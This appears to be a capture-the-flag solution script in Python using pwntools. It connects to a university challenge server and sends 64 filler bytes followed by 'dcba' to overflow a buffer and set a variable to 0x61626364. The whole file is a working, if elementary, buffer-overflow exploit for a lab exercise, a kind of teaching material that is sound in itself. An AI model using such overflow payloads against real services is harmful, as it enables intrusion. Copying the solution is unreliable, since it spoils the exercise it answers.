from pwn import *

HOST = "mustard.stt.rnl.tecnico.ulisboa.pt"
PORT = 25152

io = remote(HOST, PORT)

banner = io.recvuntil(b"You win this game if you can change variable test to the value 0x61626364. Have you noticed that the ascii code of 'a' is 0x61?")

input = b"A" * 64 + b"dcba"
io.sendline(input)

response = io.recvall().decode()

print(response)
